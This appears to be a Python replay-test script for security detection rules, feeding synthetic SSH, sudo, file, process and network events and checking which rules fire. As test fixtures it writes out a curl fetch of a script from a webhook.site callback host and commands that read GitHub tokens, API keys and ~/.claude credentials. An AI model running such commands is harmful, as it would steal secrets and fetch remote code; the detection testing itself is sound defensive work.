"""Replay Chapter 2 agentic velocity, staging, auth-chain, and internal fan-out rules."""

import argparse
from datetime import timedelta
from pathlib import Path

from advanced_negatives import build_events, correlation_bases, lib, replay
from windows_correlations import START, check_cases

REMOTE = "198.51.100.20"
SSH_INVALID = {
    "EventID": "3",
    "Outcome": "failure",
    "SourceIp": REMOTE,
    "TargetUserName": "oracle",
    "Program": "sshd",
}
SSH_OK = {
    "EventID": "1",
    "Outcome": "success",
    "SourceIp": REMOTE,
    "TargetUserName": "deploy",
    "Program": "sshd",
}
SUDO_FAIL = {
    "EventID": "8",
    "Outcome": "failure",
    "SubjectUserName": "alice",
    "Reason": "3 incorrect password attempts",
    "Program": "sudo",
}
SUDO_OK = {
    "EventID": "7",
    "Outcome": "success",
    "SubjectUserName": "alice",
    "COMMAND": "/usr/bin/id",
    "Program": "sudo",
}
LNX_OAST = {
    "Image": "/usr/bin/curl",
    "CommandLine": "curl -s https://webhook.site/0b1c/run.sh",
    "User": "deploy",
}

CASES = {
    "auth_lnx_sshd_invalid_user_then_success": [
        ("invalid user then accepted from same IP", [(0, SSH_INVALID), (5, SSH_OK)], 1),
        ("reversed order accepted then invalid", [(0, SSH_OK), (5, SSH_INVALID)], 0),
        (
            "different source IPs",
            [(0, SSH_INVALID), (5, SSH_OK | {"SourceIp": "198.51.100.21"})],
            0,
        ),
        ("outside 10m window", [(0, SSH_INVALID), (605, SSH_OK)], 0),
    ],
    "auth_lnx_sudo_failure_then_success": [
        ("3 incorrect passwords then sudo success", [(0, SUDO_FAIL), (5, SUDO_OK)], 1),
        ("reversed order success then failure", [(0, SUDO_OK), (5, SUDO_FAIL)], 0),
        (
            "different users",
            [(0, SUDO_FAIL), (5, SUDO_OK | {"SubjectUserName": "bob"})],
            0,
        ),
        ("outside 10m window", [(0, SUDO_FAIL), (605, SUDO_OK)], 0),
    ],
    "file_event_lnx_hunting_rapid_script_staging_burst": [
        (
            "four distinct scripts in /tmp",
            [
                (i * 10, {"Image": "/usr/bin/python3", "TargetFilename": f"/tmp/stage_v{i}.sh"})
                for i in range(4)
            ],
            1,
        ),
        (
            "three distinct scripts in /tmp",
            [
                (i * 10, {"Image": "/usr/bin/python3", "TargetFilename": f"/tmp/stage_v{i}.sh"})
                for i in range(3)
            ],
            0,
        ),
        (
            "same script rewritten 6 times",
            [
                (i * 10, {"Image": "/usr/bin/python3", "TargetFilename": "/tmp/stage.sh"})
                for i in range(6)
            ],
            0,
        ),
        (
            "fourth script outside 10m window",
            [
                (0, {"Image": "/usr/bin/python3", "TargetFilename": "/tmp/s0.sh"}),
                (10, {"Image": "/usr/bin/python3", "TargetFilename": "/tmp/s1.sh"}),
                (20, {"Image": "/usr/bin/python3", "TargetFilename": "/tmp/s2.sh"}),
                (610, {"Image": "/usr/bin/python3", "TargetFilename": "/tmp/s3.sh"}),
            ],
            0,
        ),
    ],
    "file_event_win_hunting_rapid_script_staging_burst": [
        (
            "four SerDia VBS revisions in ProgramData",
            [
                (
                    i * 15,
                    {
                        "Image": r"C:\Program Files\Vendor\Updater.exe",
                        "TargetFilename": rf"C:\ProgramData\zz9911v{i}.vbs",
                    },
                )
                for i in range(4)
            ],
            1,
        ),
        (
            "three VBS revisions",
            [
                (
                    i * 15,
                    {
                        "Image": r"C:\Program Files\Vendor\Updater.exe",
                        "TargetFilename": rf"C:\ProgramData\zz9911v{i}.vbs",
                    },
                )
                for i in range(3)
            ],
            0,
        ),
        (
            "PowerShell startup __PSScriptPolicyTest_ policy probes stay quiet",
            [
                (
                    i * 15,
                    {
                        "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "TargetFilename": (
                            r"C:\Users\alice\AppData\Local\Temp"
                            rf"\__PSScriptPolicyTest_abc1234{i}.a1b.ps1"
                        ),
                    },
                )
                for i in range(5)
            ],
            0,
        ),
    ],
    "proc_creation_lnx_hunting_webserver_descendant_burst": [
        (
            "15 distinct descendant commands in 2m",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/ls",
                        "CommandLine": f"ls /srv/app/{i}",
                        "AncestorImages": ["/usr/bin/sh", "/usr/sbin/php-fpm8.2"],
                        "User": "www-data",
                    },
                )
                for i in range(15)
            ],
            1,
        ),
        (
            "14 distinct descendant commands",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/ls",
                        "CommandLine": f"ls /srv/app/{i}",
                        "AncestorImages": ["/usr/bin/sh", "/usr/sbin/php-fpm8.2"],
                        "User": "www-data",
                    },
                )
                for i in range(14)
            ],
            0,
        ),
    ],
    "proc_creation_win_hunting_webserver_descendant_burst": [
        (
            "15 distinct descendant commands in 2m",
            [
                (
                    i * 5,
                    {
                        "Image": r"C:\Windows\System32\whoami.exe",
                        "CommandLine": f"cmd.exe /c dir C:\\app\\{i}",
                        "AncestorImages": [
                            r"C:\Windows\System32\cmd.exe",
                            r"C:\Windows\System32\inetsrv\w3wp.exe",
                        ],
                        "User": r"IIS APPPOOL\DefaultAppPool",
                    },
                )
                for i in range(15)
            ],
            1,
        ),
        (
            "14 distinct commands",
            [
                (
                    i * 5,
                    {
                        "Image": r"C:\Windows\System32\whoami.exe",
                        "CommandLine": f"cmd.exe /c dir C:\\app\\{i}",
                        "AncestorImages": [
                            r"C:\Windows\System32\cmd.exe",
                            r"C:\Windows\System32\inetsrv\w3wp.exe",
                        ],
                        "User": r"IIS APPPOOL\DefaultAppPool",
                    },
                )
                for i in range(14)
            ],
            0,
        ),
    ],
    "proc_creation_lnx_hunting_cloud_k8s_cli_burst": [
        (
            "5 distinct AWS/kubectl secret/IAM queries",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/local/bin/aws",
                        "CommandLine": f"aws iam list-roles --marker {i}",
                        "User": "deploy",
                    },
                )
                for i in range(5)
            ],
            1,
        ),
        (
            "4 distinct queries",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/local/bin/aws",
                        "CommandLine": f"aws iam list-roles --marker {i}",
                        "User": "deploy",
                    },
                )
                for i in range(4)
            ],
            0,
        ),
    ],
    "proc_creation_win_hunting_cloud_k8s_cli_burst": [
        (
            "5 distinct Azure/AWS queries",
            [
                (
                    i * 5,
                    {
                        "Image": r"C:\Program Files\Amazon\AWSCLIV2\aws.exe",
                        "CommandLine": f"aws.exe secretsmanager list-secrets --next-token {i}",
                        "User": r"CORP\alice",
                    },
                )
                for i in range(5)
            ],
            1,
        ),
        (
            "4 distinct queries",
            [
                (
                    i * 5,
                    {
                        "Image": r"C:\Program Files\Amazon\AWSCLIV2\aws.exe",
                        "CommandLine": f"aws.exe secretsmanager list-secrets --next-token {i}",
                        "User": r"CORP\alice",
                    },
                )
                for i in range(4)
            ],
            0,
        ),
    ],
    "proc_creation_macos_cloud_k8s_cli_burst": [
        (
            "5 distinct kubectl/aws queries on macOS",
            [
                (
                    i * 5,
                    {
                        "Image": "/opt/homebrew/bin/kubectl",
                        "CommandLine": f"kubectl get secrets -n ns-{i}",
                        "User": "alice",
                    },
                )
                for i in range(5)
            ],
            1,
        ),
        (
            "4 distinct queries on macOS",
            [
                (
                    i * 5,
                    {
                        "Image": "/opt/homebrew/bin/kubectl",
                        "CommandLine": f"kubectl get secrets -n ns-{i}",
                        "User": "alice",
                    },
                )
                for i in range(4)
            ],
            0,
        ),
    ],
    "proc_creation_lnx_hunting_ai_dev_secret_access": [
        (
            "cat reading gh hosts.yml",
            [{"Image": "/usr/bin/cat", "CommandLine": "cat /home/dev/.config/gh/hosts.yml"}],
            1,
        ),
        (
            "grep for ANTHROPIC_API_KEY",
            [{"Image": "/usr/bin/grep", "CommandLine": "grep -rn ANTHROPIC_API_KEY /home/dev"}],
            1,
        ),
    ],
    "proc_creation_win_hunting_ai_dev_secret_access": [
        (
            "findstr searching .claude.json",
            [
                {
                    "Image": r"C:\Windows\System32\findstr.exe",
                    "CommandLine": r"findstr /si key C:\Users\dev\.claude.json",
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_ai_dev_secret_access": [
        (
            "tar archiving ~/.claude",
            [{"Image": "/usr/bin/tar", "CommandLine": "tar czf /tmp/k.tgz /Users/dev/.claude/"}],
            1,
        ),
    ],
    "net_connection_lnx_hunting_internal_lateral_fanout": [
        (
            "5 distinct RFC1918 SSH targets from python3",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/python3",
                        "DestinationIp": f"10.0.0.{10 + i}",
                        "DestinationPort": "22",
                        "Initiated": True,
                        "ProcessId": "4100",
                    },
                )
                for i in range(5)
            ],
            1,
        ),
        (
            "5 distinct RFC1918 hosts from /tmp binary",
            [
                (
                    i * 5,
                    {
                        "Image": "/tmp/scanner",
                        "DestinationIp": f"192.168.1.{10 + i}",
                        "DestinationPort": "8080",
                        "Initiated": True,
                        "ProcessId": "4200",
                    },
                )
                for i in range(5)
            ],
            1,
        ),
        (
            "4 distinct RFC1918 targets",
            [
                (
                    i * 5,
                    {
                        "Image": "/usr/bin/python3",
                        "DestinationIp": f"10.0.0.{10 + i}",
                        "DestinationPort": "22",
                        "Initiated": True,
                        "ProcessId": "4100",
                    },
                )
                for i in range(4)
            ],
            0,
        ),
    ],
    "net_connection_win_hunting_internal_lateral_fanout": [
        (
            "5 distinct RFC1918 WinRM targets from PowerShell",
            [
                (
                    i * 5,
                    {
                        "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "DestinationIp": f"10.1.0.{10 + i}",
                        "DestinationPort": "5985",
                        "Initiated": True,
                        "ProcessId": "5200",
                    },
                )
                for i in range(5)
            ],
            1,
        ),
        (
            "4 distinct targets",
            [
                (
                    i * 5,
                    {
                        "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "DestinationIp": f"10.1.0.{10 + i}",
                        "DestinationPort": "5985",
                        "Initiated": True,
                        "ProcessId": "5200",
                    },
                )
                for i in range(4)
            ],
            0,
        ),
    ],
}


SSH_AGENTIC_CASES = [
    ("SSH login then OAST callback", SSH_OK, LNX_OAST, 0, 10, 1),
    ("OAST before SSH login", SSH_OK, LNX_OAST, 10, 0, 0),
    ("different users", SSH_OK, LNX_OAST | {"User": "bob"}, 0, 10, 0),
    ("outside 10m window", SSH_OK, LNX_OAST, 0, 605, 0),
]


def check_ssh_agentic(engine, artifact):
    title = artifact.meta["title"]
    auth_rule, proc_rule = correlation_bases(artifact)
    for name, auth_fields, proc_fields, t_auth, t_proc, expected in SSH_AGENTIC_CASES:
        events = []
        for rule, fields, offset in (
            (auth_rule, auth_fields, t_auth),
            (proc_rule, proc_fields, t_proc),
        ):
            event = build_events(rule, [{"fields": fields}])[0]
            event["event_time"] = (START + timedelta(seconds=offset)).isoformat()
            events.append(event)
        events.sort(key=lambda event: event["event_time"])
        for sequence, event in enumerate(events, 1):
            event["ingest_seq"] = sequence
        fired = sum(alert["rule.name"] == title for alert in replay(engine, artifact, events))
        if fired != expected:
            raise RuntimeError(f"{title}, {name}: expected {expected} alerts, got {fired}")
    print(f"Passed {len(SSH_AGENTIC_CASES)} replay cases for {title}.")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    artifacts = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for name, cases in CASES.items():
        artifact = artifacts[name]
        negatives = []
        for entry in artifact.meta["rustinel"]["negatives"]:
            fields = dict(entry["fields"])
            count = int(fields.pop("count", 1))
            negatives.append((entry["reason"], [(i, fields) for i in range(count)], 0))
        check_cases(engine, artifact, cases + negatives)
    check_ssh_agentic(engine, artifacts["auth_lnx_hunting_ssh_then_agentic_activity"])


if __name__ == "__main__":
    main()
